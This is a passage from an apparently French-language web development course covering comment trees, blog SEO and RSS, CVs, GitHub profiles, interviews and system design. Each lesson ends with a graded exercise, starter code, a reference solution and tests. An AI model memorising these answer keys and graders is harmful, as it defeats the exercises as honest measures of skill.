Des réponses aux réponses : un **arbre**. Et derrière, des personnes qui ne sont pas toujours aimables.
## Ranger un arbre à plat
Chaque commentaire garde son `parent`. Une seule requête les lit tous, et on construit l'arbre ensuite, en un passage :
```
{ id: 1, parent: null }, { id: 2, parent: 1 }, { id: 3, parent: 2 }
```
Limite la profondeur **affichée** à 2 ou 3 : au-delà, sur un téléphone, il ne reste que 40 pixels de large.
## Supprimer un commentaire qui a des réponses
Si tu l'enlèves, les réponses n'ont plus de sens. On garde sa place, sans son texte ni son auteur : « Commentaire supprimé ». S'il n'a pas de réponse, il disparaît vraiment.
## Contre les abus
- une limite de vitesse par personne ;
- un bouton « Signaler », et quelqu'un pour lire les signalements ;
- le premier commentaire d'un inconnu attend une relecture ;
- pouvoir **bloquer** quelqu'un.
Prévois-les dès le premier jour : une communauté abîmée ne se répare pas.
> Trie les réponses de la plus ancienne à la plus récente : une conversation se lit dans l'ordre. Seuls les commentaires principaux peuvent aller du plus récent au plus ancien.
@points
- Ranger un arbre à plat
- Garder la place d'un commentaire supprimé
- Prévoir signalement et blocage
- Réussir l'exercice de l'arbre
@exercice js
Écris `arbre(commentaires)`, avec `{ id, parent, auteur, texte, date, supprime }`, dans n'importe quel ordre. Rends les commentaires principaux du plus récent au plus ancien, chacun `{ id, auteur, texte, reponses }`, avec des réponses du plus ancien au plus récent. Un commentaire supprimé qui a encore une réponse visible devient `{ auteur: null, texte: "Commentaire supprimé" }` ; sinon il disparaît (et son parent supprimé aussi, s'il n'a plus rien). Un parent introuvable en fait un commentaire principal. Un seul parcours par niveau : 5 000 commentaires doivent passer sans attendre.
@depart
function arbre(commentaires) {
  return commentaires
    .filter((c) => c.parent === null)
    .map((c) => ({ ...c, reponses: commentaires.filter((r) => r.parent === c.id) }));
}
@solution
function arbre(commentaires) {
  const ids = new Set(commentaires.map((c) => c.id));
  const enfants = Map.groupBy(commentaires.toSorted((a, b) => a.date - b.date), (c) => (ids.has(c.parent) ? c.parent : null));

  const construire = (id) =>
    (enfants.get(id) ?? []).flatMap((c) => {
      const reponses = construire(c.id);
      if (!c.supprime) return [{ id: c.id, auteur: c.auteur, texte: c.texte, reponses }];
      return reponses.length ? [{ id: c.id, auteur: null, texte: "Commentaire supprimé", reponses }] : [];
    });

  return construire(null).reverse();
}
@tests
const c = (id, parent, date, supprime = false) => ({ id, parent, date, supprime, auteur: `m${id}`, texte: `t${id}` });
const forme = (l) => l.map((x) => (x.reponses.length ? [x.id, forme(x.reponses)] : x.id));
test("Principaux récents d’abord, réponses anciennes d’abord", () => egal(forme(arbre([c(5, 1, 9), c(3, null, 5), c(1, null, 1), c(4, 2, 7), c(2, 1, 3)])), [3, [1, [[2, [4]], 5]]]));
test("Seulement les champs utiles", () => egal(arbre([c(1, null, 1)]), [{ id: 1, auteur: "m1", texte: "t1", reponses: [] }]));
test("Supprimé avec une réponse : la place reste", () => { const [x] = arbre([c(1, null, 1, true), c(2, 1, 2)]); egal([x.auteur, x.texte, x.reponses[0].id], [null, "Commentaire supprimé", 2]); });
test("Supprimé sans réponse visible : il part, en chaîne", () => egal(arbre([c(1, null, 1, true), c(2, 1, 2, true)]), []));
test("Un parent disparu", () => egal(forme(arbre([c(7, 99, 1)])), [7]));
test("5 000 commentaires sans attendre", () => { const l = Array.from({ length: 5000 }, (_, i) => c(i + 1, i < 100 ? null : (i % 100) + 1, i)); const t = performance.now(); arbre(l); ok(performance.now() - t < 200, `${Math.round(performance.now() - t)} ms`); });

# 175 | Blog : être trouvé, être rapide
Le meilleur article du monde ne sert à rien si personne ne le trouve, ou s'il met 8 secondes à s'ouvrir.
## Pour les moteurs et les partages
```
<title>Apprendre React en 2026 — Blog DevNet</title>
<meta name="description" content="Le chemin que j'ai suivi, avec les erreurs à éviter." />
<link rel="canonical" href="https://devnet.test/blog/apprendre-react" />
<meta property="og:image" content="https://devnet.test/og/apprendre-react.png" />
```
Chaque page a **son** titre et **sa** description. L'image `og:image` est celle qui s'affiche quand on partage le lien.
Ajoute un `sitemap.xml` et un flux **RSS** : des lecteurs fidèles l'utilisent, sans dépendre d'un réseau social.
## Rapide
| Mesure | Question | Bon |
|---|---|---|
| LCP | quand voit-on le contenu ? | < 2,5 s |
| INP | la page répond-elle au clic ? | < 200 ms |
| CLS | la page saute-t-elle ? | < 0,1 |
Un article change rarement : fabrique la page à l'avance et sers-la depuis un cache. Donne toujours `width` et `height` aux images, pour que rien ne saute.
> Pas de texte caché, pas de mots répétés cent fois. Écris pour une personne. C'est ce que les moteurs essaient de récompenser.
@points
- Donner à chaque page un titre et une description
- Publier un sitemap et un flux RSS
- Mesurer LCP, INP et CLS
- Réussir l'exercice du flux
@exercice js
Écris `resume(markdown, max)` : le premier paragraphe (ni titre, ni liste, ni code), sans `**`, `` ` `` ni syntaxe de lien (on garde le mot), en `max` caractères au plus, coupé **entre deux mots** avec `…` si besoin (`…` compris dans `max`). Puis `flux({ titre, adresse }, articles)` : un flux RSS 2.0 valide, avec pour chaque article `title`, `link` (`adresse/blog/slug`), `guid` identique, `pubDate` (format UTC, `toUTCString`) et `description`. Tous les textes sont échappés (`&`, `<`, `>`, `"`, `'`).
@depart
function resume(markdown, max) {
  return markdown.slice(0, max);
}

function flux({ titre, adresse }, articles) {
  return `<rss><channel><title>${titre}</title></channel></rss>`;
}
@solution
function resume(markdown, max) {
  const blocs = markdown.replace(/```[\s\S]*?(```|$)/g, "").split(/\n\s*\n|\n(?=#)|(?<=^#.*)\n/m);
  const premier = blocs.map((b) => b.trim()).find((b) => b && !/^(#|- )/.test(b)) ?? "";
  const texte = premier.replace(/\[([^\]]+)\]\([^)]+\)/g, "$1").replace(/\*\*|`/g, "").replace(/\s+/g, " ");
  if (texte.length <= max) return texte;
  const coupe = texte.slice(0, max);
  const espace = coupe.lastIndexOf(" ");
  return `${(espace > 0 ? coupe.slice(0, espace) : coupe.slice(0, max - 1)).replace(/[\s,;:.]+$/, "")}…`;
}

const SIGNES = { "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&apos;" };
const net = (texte) => String(texte).replace(/[&<>"']/g, (s) => SIGNES[s]);
const balise = (nom, texte) => `<${nom}>${net(texte)}</${nom}>`;

function flux({ titre, adresse }, articles) {
  const lignes = articles.map((a) => {
    const lien = `${adresse}/blog/${a.slug}`;
    return `<item>${balise("title", a.titre)}${balise("link", lien)}${balise("guid", lien)}${balise("pubDate", new Date(a.date).toUTCString())}${balise("description", a.resume)}</item>`;
  });
  return `<?xml version="1.0" encoding="UTF-8"?>
<rss version="2.0"><channel>${balise("title", titre)}${balise("link", adresse)}${balise("description", titre)}${lignes.join("")}</channel></rss>`;
}
@tests
test("Le premier vrai paragraphe", () => egal(resume("# Titre\n\n- liste\n\n```js\nx\n```\n\nVoici **le** [guide](https://a.cg) avec `code`.\n\nSuite", 99), "Voici le guide avec code."));
test("Coupé entre deux mots, dans la limite", () => { const r = resume("Apprendre à programmer demande du temps et du courage", 25); ok(r.length <= 25 && r.endsWith("…"), r); ok("Apprendre à programmer demande".startsWith(r.slice(0, -1)) && !/program…|deman…/.test(r), r); });
test("Rien à résumer", () => egal(resume("# Titre seul", 50), ""));
const lu = (x) => new DOMParser().parseFromString(x, "text/xml"); const A = [{ titre: "HTML <b> & l'écran", slug: "html", date: "2026-12-27T10:00:00Z", resume: 'Dit "oui"' }];
test("Le flux est du XML valide", () => { const d = lu(flux({ titre: "Blog & co", adresse: "https://devnet.test" }, A)); ok(!d.querySelector("parsererror"), "XML cassé"); egal([d.documentElement.getAttribute("version"), d.querySelector("channel > title").textContent], ["2.0", "Blog & co"]); });
test("Chaque article a ses informations", () => { const i = lu(flux({ titre: "B", adresse: "https://devnet.test" }, A)).querySelector("item"); const t = (n) => i.querySelector(n)?.textContent; egal([t("title"), t("link"), t("guid"), t("pubDate"), t("description")], ["HTML <b> & l'écran", "https://devnet.test/blog/html", "https://devnet.test/blog/html", "Sun, 27 Dec 2026 10:00:00 GMT", 'Dit "oui"']); });

# 176 | Métier : un CV qui se lit en dix secondes
La personne qui recrute parcourt ton CV en quelques secondes. Elle cherche une seule chose : **sais-tu faire ce dont j'ai besoin ?**
## Une page, dans cet ordre
1. Nom, ville, e-mail, lien GitHub, lien du portfolio.
2. Une phrase : « Développeur full stack JavaScript, 3 projets en ligne. »
3. **Projets**, avant les diplômes si tu débutes.
4. Compétences, seulement celles que tu peux défendre.
5. Formation et expérience, même hors informatique.
## Une ligne de projet
**Verbe + quoi + avec quoi + résultat.**
| Faible | Fort |
|---|---|
| « Site e-commerce en React » | « Créé une boutique en ligne (React, Node, MongoDB) avec paiement Mobile Money ; page d'accueil en 1,2 s » |
| « Travail en équipe » | « Relu 40 demandes de fusion dans une équipe de 4 » |
Un chiffre vrai vaut dix adjectifs. Pas de chiffre ? Dis ce que le projet permet de faire.
## À ne pas mettre
Des barres « JavaScript 80 % » (80 % de quoi ?), une liste de 40 outils, une photo si ce n'est pas l'usage du pays, et surtout **un mensonge** : il tombe à la première question.
> Adapte l'ordre à chaque offre : reprends ses mots, s'ils sont vrais pour toi.
@points
- Tenir sur une page
- Réécrire trois projets avec un verbe et un résultat
- Faire relire par deux personnes
- Réussir l'exercice du relecteur
@exercice html
Écris ton CV en HTML et CSS, sur une page. Il faut : un `h1` (ton nom), un lien `mailto:` et un lien GitHub, trois sections avec un `h2` (`Projets` en premier, `Compétences`, `Formation`), au moins **trois** projets en `article`, chacun avec un `h3`, un lien et une ligne `p` qui contient un **nombre**. Une largeur de 800 pixels au plus. À l'impression (`@media print`), les liens de projet montrent leur adresse avec `::after`.
@depart
<h1>Mon CV</h1>
<p>Je suis motivé et dynamique.</p>
@solution
<style>
  body { font: 1rem/1.5 system-ui, sans-serif; color: #1c1a17; max-width: 720px; margin: 0 auto; padding: 24px; }
  h1 { margin: 0; line-height: 1.1; }
  h2 { font-size: 1.1rem; border-bottom: 1px solid #cfc8bc; margin: 28px 0 12px; }
  h3 { font-size: 1rem; margin: 0; }
  article p { margin: 2px 0 14px; }
  a { color: #1f4b8f; }
  @media print {
    article a::after { content: " (" attr(href) ")"; font-size: 0.8em; }
  }
</style>
<header>
  <h1>Awa Mbemba</h1>
  <p>Développeuse full stack JavaScript, trois projets en ligne. Brazzaville.</p>
  <p><a href="mailto:awa@exemple.cg">awa@exemple.cg</a> · <a href="https://github.com/awa">github.com/awa</a></p>
</header>
<main>
  <section>
    <h2>Projets</h2>
    <article>
      <h3><a href="https://boutique.exemple.cg">Boutique Mango</a></h3>
      <p>Créé une boutique React et Node avec paiement mobile ; accueil affiché en 1,2 seconde.</p>
    </article>
    <article>
      <h3><a href="https://rdv.exemple.cg">Rendez-vous</a></h3>
      <p>Conçu un agenda en ligne pour 3 coiffeuses, sans double réservation.</p>
    </article>
    <article>
      <h3><a href="https://blog.exemple.cg">Carnet</a></h3>
      <p>Écrit une plateforme de blog avec 45 tests automatiques.</p>
    </article>
  </section>
  <section>
    <h2>Compétences</h2>
    <p>JavaScript, React, Node, Express, MongoDB, Git, tests.</p>
  </section>
  <section>
    <h2>Formation</h2>
    <p>Parcours 180 jours, DevNet, 2026.</p>
  </section>
</main>
@tests
test("Ton nom et de quoi te joindre", () => { ok($("h1")?.textContent.trim().length > 3, "h1 absent"); ok($('a[href^="mailto:"]'), "lien e-mail absent"); ok($('a[href*="github.com/"]'), "lien GitHub absent"); });
test("Les projets viennent en premier", () => { const t = $$("h2").map((h) => h.textContent.trim()); egal(t[0], "Projets"); ok(t.includes("Compétences") && t.includes("Formation"), t.join(", ")); });
test("Trois projets avec un lien et un chiffre", () => { const p = $$("article"); ok(p.length >= 3, `${p.length} projet(s)`); ok(p.every((a) => a.querySelector("h3") && a.querySelector("a[href]") && /\d/.test(a.querySelector("p")?.textContent ?? "")), "il manque un h3, un lien ou un nombre"); });
test("Une largeur confortable", () => ok([document.body, ...$$("body *")].some((e) => e.contains($("h2")) && parseFloat(getComputedStyle(e).maxWidth) <= 800), "largeur sans limite"));
test("À l’impression, les adresses se voient", () => { const print = [...document.styleSheets].flatMap((s) => [...s.cssRules]).filter((r) => r.media && r.conditionText?.includes("print")); ok(print.some((r) => /::after/.test(r.cssText) && /attr\(href\)/.test(r.cssText)), "règle d’impression absente"); });

# 177 | Métier : un profil GitHub soigné
Un recruteur clique sur ton GitHub. Il voit 63 dépôts, dont `test`, `test2`, `nouveau-projet-final-2`. Il repart. **Trois beaux projets valent mieux que soixante.**
## Le grand ménage
1. **Épingle** tes 3 à 6 meilleurs projets.
2. Rends privés les essais, ou archive-les. Inutile de supprimer.
3. Pour chaque projet épinglé : description, lien vers le site, README avec capture.
4. Un README de profil : un dépôt qui porte ton nom d'utilisateur.
## Des commits qui racontent
| Avant | Après |
|---|---|
| `fix` | `Corrige le total quand le panier est vide` |
| `update` | `Ajoute la recherche par ville` |
Commence par un verbe, dis ce que ça **change**. Un collègue doit comprendre sans ouvrir le code.
## Une histoire honnête
Des petits commits réguliers montrent comment tu réfléchis. Un seul commit « projet terminé » de 200 fichiers ne montre rien. Et ne fabrique pas de faux carrés verts : cela se voit.
## Avant de rendre public
Cherche une clé oubliée dans **tout** l'historique (jour 155). Ajoute une licence si tu veux qu'on réutilise ton code.
> Contribuer au projet de quelqu'un d'autre, même pour corriger une faute dans la documentation, montre que tu sais travailler avec des inconnus.
@points
- Épingler tes meilleurs projets
- Écrire des messages de commit clairs
- Vérifier l'historique avant de publier
- Réussir l'exercice du ménage
@exercice terminal
Le dépôt a été laissé en désordre. Retire `.env` du suivi **sans effacer le fichier** (`git rm --cached`), ajoute-le à `.gitignore`, supprime `test2.js`, écris un `README.md` qui contient `# Météo` et `## Lancer le projet`, et enregistre le tout avec un message qui commence par un verbe : `Nettoie`, `Ajoute` ou `Retire`. Supprime enfin la branche `essai`, déjà fusionnée.
@avant
{"index.js":"console.log(\"météo\");\n","test2.js":"// essai\n",".env":"CLE=abc\n","$":"git init\ngit add .\ngit commit -m \"update\"\ngit branch essai"}
@solution
git rm --cached .env
echo ".env" > .gitignore
rm test2.js
echo "# Météo" > README.md
echo "## Lancer le projet" >> README.md
echo "npm start" >> README.md
git add .
git commit -m "Nettoie le dépôt et ajoute un README"
git branch -d essai
@tests
.env n’est plus suivi :: passuivi .env
Le fichier .env est toujours là :: fichier .env
.gitignore l’écarte :: contient .gitignore ^\.env|\n\.env
test2.js a disparu :: absent test2.js
Le README dit comment lancer le projet :: contient README.md # Météo[\s\S]*## Lancer le projet
Le message raconte :: message ^(Nettoie|Ajoute|Retire)
Tout est enregistré :: propre
La branche essai est supprimée :: pasbranche essai

# 178 | Métier : l'entretien technique
On ne cherche pas quelqu'un qui sait tout. On cherche quelqu'un avec qui résoudre un problème.
## La méthode, à voix haute
1. **Reformule** : « Si je comprends bien, on cherche… »
2. **Demande** : la liste peut-elle être vide ? Très grande ? Triée ?
3. **Un exemple** à la main.
4. **Une solution simple**, même lente. Dis-le : « Ça marche, en N². »
5. **Améliore**, puis **essaie** les cas limites toi-même.
Le silence est ton ennemi. Une fausse piste expliquée vaut mieux qu'une bonne réponse muette.
## Mesurer sans calculer
| | 1 000 éléments | 1 000 000 |
|---|---|---|
| O(1) : lire dans une `Map` | 1 | 1 |
| O(n) : une boucle | 1 000 | 1 000 000 |
| O(n²) : une boucle dans une boucle | 1 000 000 | 1 000 000 000 000 |
L'astuce la plus rentable : une `Map` remplace souvent la boucle du dedans.
## Les questions qui reviennent
La différence entre `==` et `===`, une fermeture, `this`, la boucle d'événements, une clé dans une liste React, ce qui se passe entre une adresse tapée et une page affichée. Explique chacune à un ami en deux minutes.
> « Je ne sais pas, mais voici comment je chercherais. » C'est une bonne réponse. Prépare aussi tes questions : toi aussi, tu choisis.
@points
- Dérouler la méthode à voix haute
- Remplacer une boucle par une `Map`
- Expliquer six questions classiques à un ami
- Réussir les trois exercices d'entretien
@exercice js
Trois classiques. `paire(nombres, somme)` : les **indices** `[i, j]` (`i < j`) de deux nombres dont la somme convient, ou `null`. `equilibre(texte)` : les `()`, `[]`, `{}` se ferment-ils dans le bon ordre ? (Le reste est ignoré.) `plusLongue(texte)` : la longueur de la plus longue suite de caractères **sans répétition**. Chaque fonction doit passer 200 000 éléments sans attendre : une seule boucle.
@depart
function paire(nombres, somme) {
  for (let i = 0; i < nombres.length; i += 1) {
    for (let j = 0; j < nombres.length; j += 1) {
      if (nombres[i] + nombres[j] === somme) return [i, j];
    }
  }
  return null;
}

function equilibre(texte) {
  return texte.split("(").length === texte.split(")").length;
}

function plusLongue(texte) {
  return new Set(texte).size;
}
@solution
function paire(nombres, somme) {
  const vus = new Map();
  for (const [j, n] of nombres.entries()) {
    if (vus.has(somme - n)) return [vus.get(somme - n), j];
    if (!vus.has(n)) vus.set(n, j);
  }
  return null;
}

const OUVRE = { ")": "(", "]": "[", "}": "{" };

function equilibre(texte) {
  const pile = [];
  for (const signe of texte) {
    if ("([{".includes(signe)) pile.push(signe);
    else if (signe in OUVRE && pile.pop() !== OUVRE[signe]) return false;
  }
  return pile.length === 0;
}

function plusLongue(texte) {
  const derniere = new Map();
  let debut = 0;
  let record = 0;
  let i = 0;
  for (const signe of texte) {
    if (derniere.has(signe)) debut = Math.max(debut, derniere.get(signe) + 1);
    derniere.set(signe, i);
    record = Math.max(record, i - debut + 1);
    i += 1;
  }
  return record;
}
@tests
test("Une paire", () => { egal([paire([2, 7, 11, 15], 9), paire([3, 2, 4], 6), paire([5], 10), paire([], 0)], [[0, 1], [1, 2], null, null]); egal(paire([5, 5], 10), [0, 1]); });
test("Les parenthèses", () => egal(["(a[b]{c})", "(]", "([)]", "((", ")", "", "f(x) => [1]"].map(equilibre), [true, false, false, false, false, true, true]));
test("La plus longue suite", () => egal(["abcabcbb", "bbbb", "", "abba", "pwwkew", "déjà"].map(plusLongue), [3, 1, 0, 2, 3, 4]));
test("Vite, même avec beaucoup d’éléments", () => { const n = Array.from({ length: 200000 }, (_, i) => i); const t = performance.now(); egal(paire(n, -1), null); equilibre("([{}])".repeat(33000)); plusLongue("abcdefghij".repeat(20000)); const d = performance.now() - t; ok(d < 4000, `${Math.round(d)} ms`); });

# 179 | Concevoir un système : les pièces
« Conçois un service comme WhatsApp. » La question fait peur. On attend une discussion ordonnée, pas une réponse parfaite.
## L'ordre de la discussion
1. **Quoi** : envoyer un message, le recevoir, voir s'il est lu. Pas les appels.
2. **Combien** : un million de personnes, 40 messages par jour chacune.
3. **Les données** et les routes.
4. **Le dessin** : qui parle à qui.
5. **Ce qui casse** en premier, et comment l'éviter.
## Compter à la louche
40 millions de messages par jour ÷ 86 400 secondes ≈ **460 par seconde**. Multiplie par 5 pour les heures chargées : 2 300. À 200 octets chacun : 8 Go par jour. Ces trois lignes décident de la moitié du dessin.
## Les pièces
| Pièce | Rôle |
|---|---|
| répartiteur | partage les visites entre plusieurs serveurs |
| cache | évite de redemander la même chose |
| file d'attente | fait plus tard ce qui peut attendre |
| copies de la base | plusieurs lisent, une seule écrit |
| découpage | chaque partie des données a sa base |
| CDN | rapproche images et fichiers des gens |
> N'ajoute une pièce que pour résoudre un problème **chiffré**. Un seul serveur bien écrit et une bonne base suffisent à beaucoup d'entreprises.
@points
- Suivre les cinq étapes
- Estimer visites et stockage
- Dire quel problème chaque pièce résout
- Réussir l'exercice du répartiteur
@exercice js
Écris `estimer({ personnes, parJour, octets, pointe })` → `{ parSeconde, enPointe, goParJour }` (les deux premiers arrondis à l'entier **supérieur**, 1 Go = 10⁹ octets, une décimale). Puis `creerAnneau(serveurs, points)`, un **hachage cohérent** : `ou(cle)` donne toujours le même serveur, `retirer(nom)` et `ajouter(nom)` ne déplacent que le strict nécessaire. Chaque serveur occupe `points` places sur l'anneau ; une clé va au premier point qui la suit. `hacher(texte)` est fournie.
@avant
window.hacher = (texte) => { let h = 2166136261; for (const l of texte) h = Math.imul(h ^ l.codePointAt(0), 16777619); h = Math.imul(h ^ (h >>> 16), 2246822507); h = Math.imul(h ^ (h >>> 13), 3266489909); return (h ^ (h >>> 16)) >>> 0; };
@depart
function estimer({ personnes, parJour, octets, pointe }) {
  return { parSeconde: personnes * parJour, enPointe: 0, goParJour: 0 };
}

function creerAnneau(serveurs, points) {
  return {
    ou: (cle) => serveurs[hacher(cle) % serveurs.length],
    retirer: (nom) => { serveurs = serveurs.filter((s) => s !== nom); },
    ajouter: (nom) => { serveurs = [...serveurs, nom]; },
  };
}
@solution
function estimer({ personnes, parJour, octets, pointe }) {
  const total = personnes * parJour;
  return {
    parSeconde: Math.ceil(total / 86_400),
    enPointe: Math.ceil((total * pointe) / 86_400),
    goParJour: Math.round((total * octets) / 1e8) / 10,
  };
}

function creerAnneau(serveurs, points) {
  let anneau = [];
  const placer = (nom) => Array.from({ length: points }, (_, i) => ({ nom, place: hacher(`${nom}#${i}`) }));
  const ajouter = (nom) => {
    anneau = [...anneau, ...placer(nom)].sort((a, b) => a.place - b.place);
  };
  serveurs.forEach(ajouter);

  return {
    ajouter,
    retirer(nom) {
      anneau = anneau.filter((p) => p.nom !== nom);
    },
    ou(cle) {
      const place = hacher(cle);
      let bas = 0;
      let haut = anneau.length;
      while (bas < haut) {
        const milieu = (bas + haut) >> 1;
        if (anneau[milieu].place < place) bas = milieu + 1;
        else haut = milieu;
      }
      return anneau[bas % anneau.length].nom;
    },
  };
}
@tests
test("L’estimation de la leçon", () => egal(estimer({ personnes: 1e6, parJour: 40, octets: 200, pointe: 5 }), { parSeconde: 463, enPointe: 2315, goParJour: 8 }));
const cles = Array.from({ length: 6000 }, (_, i) => `membre-${i}`); const carte = (a) => cles.map((c) => a.ou(c));
const an = creerAnneau(["a", "b", "c"], 150); const avant = carte(an);
test("Toujours la même réponse", () => egal(carte(an), avant));
test("Une répartition à peu près égale", () => { const n = Object.values(Object.groupBy(avant, (x) => x)).map((l) => l.length); ok(n.length === 3 && Math.min(...n) > 1300 && Math.max(...n) < 2800, n.join(", ")); });
test("Retirer b ne déplace que les clés de b", () => { an.retirer("b"); const apres = carte(an); ok(apres.every((s, i) => s !== "b" && (avant[i] === "b" || s === avant[i])), "d’autres clés ont bougé"); });
test("Le remettre redonne la même carte", () => { an.ajouter("b"); egal(carte(an), avant); });
test("Un quatrième ne prend que sa part", () => { an.ajouter("d"); const apres = carte(an); const b = apres.filter((s, i) => s !== avant[i]); ok(b.every((s) => s === "d"), "une clé est allée ailleurs que sur d"); ok(b.length > 800 && b.length < 2300, `${b.length} clés déplacées`); });

# 180 | Concevoir un système : le dernier jour
Tu as commencé par une balise `<h1>`. Aujourd'hui, tu conçois un système. Prends une minute pour mesurer le chemin.
## Un cas complet : un fil d'actualité
Comment construire le fil de quelqu'un qui suit 300 personnes ?
| Façon | Publier | Lire |
|---|---|---|
| **à la lecture** : chercher les posts des 300 | instantané | lent |
| **à l'écriture** : copier le post dans chaque fil | lent | instantané |
| **les deux** | copie pour presque tous, sauf les comptes suivis par des millions | rapide |
Il n'y a pas de bonne réponse sans chiffres. C'est toute la leçon : **un choix technique est un échange**, et ton métier est de dire lequel, et pourquoi.
## Quand une pièce tombe
Un **disjoncteur** : après plusieurs échecs, on arrête d'appeler un service en panne pendant un moment, au lieu de faire attendre tout le monde. Le reste du site continue.
## Et maintenant ?
1. Passe l'examen final et reçois ta certification DevNet.
2. Mets ton meilleur projet en ligne, et montre-le.
3. Aide quelqu'un qui commence au jour 1. Expliquer est la meilleure façon d'apprendre.
4. Continue : TypeScript, tests, une base SQL en profondeur, ou le mobile.
> Tu n'as pas fini d'apprendre, et tu n'auras jamais fini. Mais tu sais maintenant apprendre. C'est cela, le métier. Bravo.
@points
- Comparer deux façons de construire un fil
- Expliquer un choix par ses échanges
- Présenter ton meilleur projet à quelqu'un
- Réussir le dernier exercice
@exercice js
Écris `creerFil({ seuil })`, avec la stratégie mixte. `suivre(qui, auteur)` ; `publier(auteur, texte, date)` : copie le post dans le fil de chaque abonné, **sauf** si l'auteur a `seuil` abonnés ou plus (il est alors lu à la demande) ; `lire(qui, n)` : les `n` posts les plus récents des personnes suivies, `{ auteur, texte, date }`, sans doublon, même si un auteur a franchi le seuil entre-temps ; `copies()` : le nombre total de copies faites. Puis `creerDisjoncteur(appel, { echecs, pause, maintenant })` : après `echecs` échecs à la suite, refuse avec « Service en pause » sans appeler pendant `pause` ms, puis laisse passer **un** essai.
@depart
function creerFil({ seuil }) {
  const posts = [];
  return {
    suivre() {},
    publier(auteur, texte, date) { posts.push({ auteur, texte, date }); },
    lire: (qui, n) => posts.slice(0, n),
    copies: () => 0,
  };
}

function creerDisjoncteur(appel, { echecs, pause, maintenant }) {
  return appel;
}
@solution
function creerFil({ seuil }) {
  const abonnes = new Map();
  const suivis = new Map();
  const fils = new Map();
  const grands = new Map();
  let copies = 0;
  const dans = (carte, cle, vide) => {
    if (!carte.has(cle)) carte.set(cle, vide);
    return carte.get(cle);
  };

  return {
    suivre(qui, auteur) {
      dans(abonnes, auteur, new Set()).add(qui);
      dans(suivis, qui, new Set()).add(auteur);
    },
    publier(auteur, texte, date) {
      const post = { auteur, texte, date };
      const lecteurs = dans(abonnes, auteur, new Set());
      if (lecteurs.size >= seuil) return void dans(grands, auteur, []).push(post);
      for (const qui of lecteurs) {
        dans(fils, qui, []).push(post);
        copies += 1;
      }
    },
    lire(qui, n) {
      const directs = [...dans(suivis, qui, new Set())].flatMap((auteur) => grands.get(auteur) ?? []);
      return [...new Set([...dans(fils, qui, []), ...directs])].sort((a, b) => b.date - a.date).slice(0, n);
    },
    copies: () => copies,
  };
}

function creerDisjoncteur(appel, { echecs, pause, maintenant }) {
  let suite = 0;
  let reprise = 0;
  return async (...infos) => {
    if (suite >= echecs) {
      if (maintenant() < reprise) throw new Error("Service en pause");
      reprise = maintenant() + pause;
    }
    try {
      const reponse = await appel(...infos);
      suite = 0;
      return reponse;
    } catch (erreur) {
      suite += 1;
      if (suite >= echecs) reprise = maintenant() + pause;
      throw erreur;
    }
  };
}
@tests
const f = creerFil({ seuil: 3 }); const lu = (q, n = 9) => f.lire(q, n).map((p) => p.texte);
test("Un petit compte est copié", () => { f.suivre("awa", "brice"); f.suivre("chris", "brice"); f.publier("brice", "b1", 1); egal([lu("awa"), lu("chris"), lu("brice"), f.copies()], [["b1"], ["b1"], [], 2]); });
test("Un grand compte est lu à la demande", () => { for (const q of ["awa", "chris", "dan"]) f.suivre(q, "star"); f.publier("star", "s1", 2); egal([lu("awa"), lu("dan"), f.copies()], [["s1", "b1"], ["s1"], 2]); });
test("Passer le seuil ne perd ni ne double rien", () => { f.suivre("dan", "brice"); f.publier("brice", "b2", 3); egal(lu("awa"), ["b2", "s1", "b1"]); egal(f.copies(), 2); });
test("Les plus récents d’abord, et pas plus que demandé", () => egal([lu("awa", 2), f.lire("awa", 1)], [["b2", "s1"], [{ auteur: "brice", texte: "b2", date: 3 }]]));
let t = 0, appels = 0, casse = true; const d = creerDisjoncteur(async (x) => { appels += 1; if (casse) throw new Error("panne"); return x; }, { echecs: 2, pause: 100, maintenant: () => t });
const refus = async () => (await leve(() => d(1))).message;
test("Le disjoncteur s’ouvre", async () => { egal([await refus(), await refus(), await refus()], ["panne", "panne", "Service en pause"]); egal(appels, 2); });
test("Un essai après la pause, puis il se referme", async () => { t = 100; egal(await refus(), "panne"); egal(await refus(), "Service en pause"); egal(appels, 3); casse = false; t = 200; egal([await d(7), await d(8)], [7, 8]); egal(appels, 5); });
test("Un seul essai à la fois", async () => { casse = true; appels = 0; await refus(); await refus(); t = 300; const r = await Promise.allSettled([d(1), d(2), d(3)]); egal(appels, 3); ok(r.every((x) => x.status === "rejected"), "réponse inattendue"); });
